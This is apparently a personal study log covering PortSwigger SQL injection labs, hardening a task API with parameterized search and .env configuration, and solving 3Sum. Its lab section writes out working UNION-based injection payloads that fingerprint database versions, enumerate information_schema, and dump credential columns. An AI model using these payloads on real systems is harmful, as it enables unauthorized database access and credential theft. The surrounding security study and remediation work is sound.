# Day 11: SQLi Database Enumeration, `.env` Config & 3Sum

**Date:** December 9, 2026  
**Focus:** Fingerprinting database versions and enumerating unknown schemas via `information_schema` in PortSwigger, externalizing config with `pydantic-settings` and adding a parameterized search filter in `secure-task-api`, and solving 3Sum ($O(n^2)$).

---

## 1. Examining the Database in SQL Injection
When table and column names are unknown, attackers fingerprint the database engine and query built-in metadata views (`information_schema`) to map out the schema before dumping credentials.

| Database Engine | Version Query | Comment Syntax |
| :--- | :--- | :--- |
| MySQL | `SELECT @@version` | `-- ` (space required) or `#` (`%23`) |
| Microsoft SQL Server | `SELECT @@version` | `--` |
| PostgreSQL | `SELECT version()` | `--` |
| Oracle | `SELECT banner FROM v$version` | `--` |

### Labs Completed (PortSwigger Practitioner)
1. **Querying the database type and version on MySQL and Microsoft:**
   * Determined the column count in Burp Repeater and injected `' UNION SELECT @@version, NULL#` (URL-encoded as `%23`) to extract the MySQL version string.
2. **Listing the database contents on non-Oracle databases:**
   * Listed all tables: `' UNION SELECT table_name, NULL FROM information_schema.tables--`
   * Listed columns for the target `users_*` table: `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_xxxxxx'--`
   * Dumped the `username_*` and `password_*` columns to log in as `administrator`.

---

## 2. Remediation & Hardening (`secure-task-api`)
* **Why Obfuscated Table Names Fail:** Randomizing table names (e.g., `users_abcdef`) provides zero protection against SQLi because `information_schema` exposes them immediately. Only parameterized queries stop enumeration.
* **Environment-Based Config (`app/config.py`):** Replaced hardcoded database URLs with `pydantic-settings` (`BaseSettings`), loading `DATABASE_URL` from `.env` (ignored by Git) with a safe `.env.example` template committed to the repo.
* **Safe Search Filtering:** Added `GET /tasks?search=...` using SQLAlchemy's parameterized `.ilike(f"%{search}%")` instead of raw SQL `LIKE` concatenation. Verified via `pytest` that SQLi payloads in `search` safely return `[]` (`200 OK`).

---

## 3. Day 11 Progress
* Solved PortSwigger Practitioner Labs: *Querying the database type and version on MySQL and Microsoft* and *Listing the database contents on non-Oracle databases*.
* Added `pydantic-settings` (`app/config.py`, `.env.example`), parameterized `GET /tasks?search=...`, and new `pytest` search/SQLi tests to `secure-task-api`.
* Solved **3Sum** (LeetCode 15) in Python using sorting + Two Pointers with duplicate skipping ($O(n^2)$ time).
